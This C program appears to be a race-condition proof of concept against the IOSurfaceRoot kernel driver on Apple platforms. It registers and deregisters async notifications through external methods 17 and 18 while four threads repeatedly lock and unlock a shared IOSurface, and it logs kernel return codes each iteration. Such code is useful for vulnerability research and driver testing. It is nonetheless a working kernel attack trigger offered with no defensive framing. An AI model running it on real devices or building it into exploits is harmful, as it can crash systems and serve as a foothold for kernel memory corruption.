#include <IOSurface/IOSurfaceRef.h>
#include <IOKit/IOKitLib.h>
#include <CoreFoundation/CoreFoundation.h>

#include <fcntl.h>
#include <mach/mach.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/stat.h>
#include <unistd.h>

static atomic_int running;
static IOSurfaceRef shared_surface;

static void *locker(void *arg) {
    (void)arg;
    uint32_t seed = 0;
    while (atomic_load(&running)) {
        IOSurfaceLock(shared_surface, 0, &seed);
        IOSurfaceUnlock(shared_surface, 0, &seed);
    }
    return NULL;
}

static IOSurfaceRef make_surface(void) {
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    int32_t width = 64, height = 4, bpe = 4, bpr = 256, pixel = 'BGRA';
    CFNumberRef nw = CFNumberCreate(NULL, kCFNumberSInt32Type, &width);
    CFNumberRef nh = CFNumberCreate(NULL, kCFNumberSInt32Type, &height);
    CFNumberRef nb = CFNumberCreate(NULL, kCFNumberSInt32Type, &bpe);
    CFNumberRef nr = CFNumberCreate(NULL, kCFNumberSInt32Type, &bpr);
    CFNumberRef np = CFNumberCreate(NULL, kCFNumberSInt32Type, &pixel);
    CFDictionarySetValue(props, kIOSurfaceWidth, nw);
    CFDictionarySetValue(props, kIOSurfaceHeight, nh);
    CFDictionarySetValue(props, kIOSurfaceBytesPerElement, nb);
    CFDictionarySetValue(props, kIOSurfaceBytesPerRow, nr);
    CFDictionarySetValue(props, kIOSurfacePixelFormat, np);
    IOSurfaceRef surface = IOSurfaceCreate(props);
    CFRelease(nw); CFRelease(nh); CFRelease(nb); CFRelease(nr); CFRelease(np);
    CFRelease(props);
    return surface;
}

static kern_return_t register_key(io_connect_t connection, mach_port_t wake, uint32_t key) {
    uint64_t input[3] = {1, ((uint64_t)key << 32) | 0xABCD, 0xEF01};
    uint64_t reference = 0x1122334455667788ULL;
    uint32_t output = 0;
    return IOConnectCallAsyncMethod(connection, 17, wake, &reference, 1, NULL, 0,
                                    input, sizeof input, NULL, &output, NULL, NULL);
}

static kern_return_t deregister_async(io_connect_t connection, mach_port_t wake) {
    uint64_t input[3] = {1, 0x55AA0000, 0xEF01};
    uint64_t reference = 0x1122334455667788ULL;
    uint32_t output = 0;
    return IOConnectCallAsyncMethod(connection, 18, wake, &reference, 1, NULL, 0,
                                    input, sizeof input, NULL, &output, NULL, NULL);
}

static kern_return_t deregister_sync(io_connect_t connection) {
    uint64_t input[3] = {1, 0x55AA0000, 0xEF01};
    size_t output_size = 0;
    return IOConnectCallStructMethod(connection, 18, input, sizeof input, NULL,
                                     &output_size);
}

static void progress(int fd, int iteration, kern_return_t reg, kern_return_t dereg,
                     kern_return_t sync_dereg, kern_return_t again) {
    char line[256];
    int n = snprintf(line, sizeof line,
                    "iter=%d reg=0x%x dereg=0x%x sync=0x%x rereg=0x%x\n",
                    iteration, (unsigned)reg, (unsigned)dereg,
                    (unsigned)sync_dereg, (unsigned)again);
    if (fd >= 0) { write(fd, line, (size_t)n); fsync(fd); }
    fputs(line, stdout); fflush(stdout);
}

int main(int argc, char **argv) {
    int iterations = argc > 1 ? atoi(argv[1]) : 200;
    if (iterations <= 0) iterations = 200;
    io_service_t service = IOServiceGetMatchingService(
        kIOMainPortDefault, IOServiceMatching("IOSurfaceRoot"));
    if (!service) { fprintf(stderr, "no IOSurfaceRoot\n"); return 1; }

    mkdir("/private/var/tmp/iosurface-dereg-race", 0755);
    int pfd = open("/private/var/tmp/iosurface-dereg-race/progress.txt",
                   O_WRONLY | O_CREAT | O_TRUNC, 0600);

    for (int iteration = 0; iteration < iterations; iteration++) {
        io_connect_t connection = 0;
        if (IOServiceOpen(service, mach_task_self(), 0, &connection) != KERN_SUCCESS) {
            break;
        }
        mach_port_t wake = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &wake) != KERN_SUCCESS) {
            IOServiceClose(connection);
            break;
        }
        kern_return_t reg = register_key(connection, wake, 0x54400000u + (uint32_t)iteration);
        shared_surface = make_surface();
        if (!shared_surface) {
            IOServiceClose(connection);
            mach_port_mod_refs(mach_task_self(), wake, MACH_PORT_RIGHT_RECEIVE, -1);
            break;
        }

        atomic_store(&running, 1);
        pthread_t threads[4];
        for (int i = 0; i < 4; i++) pthread_create(&threads[i], NULL, locker, NULL);
        usleep((useconds_t)(200 + (iteration % 40) * 25));

        kern_return_t dereg = deregister_async(connection, wake);
        kern_return_t sync_dereg = deregister_sync(connection);
        kern_return_t again = register_key(connection, wake, 0x54500000u + (uint32_t)iteration);
        progress(pfd, iteration, reg, dereg, sync_dereg, again);

        IOServiceClose(connection);
        atomic_store(&running, 0);
        for (int i = 0; i < 4; i++) pthread_join(threads[i], NULL);
        CFRelease(shared_surface);
        shared_surface = NULL;
        mach_port_mod_refs(mach_task_self(), wake, MACH_PORT_RIGHT_RECEIVE, -1);
    }

    if (pfd >= 0) close(pfd);
    IOObjectRelease(service);
    printf("deregister race complete\n");
    return 0;
}
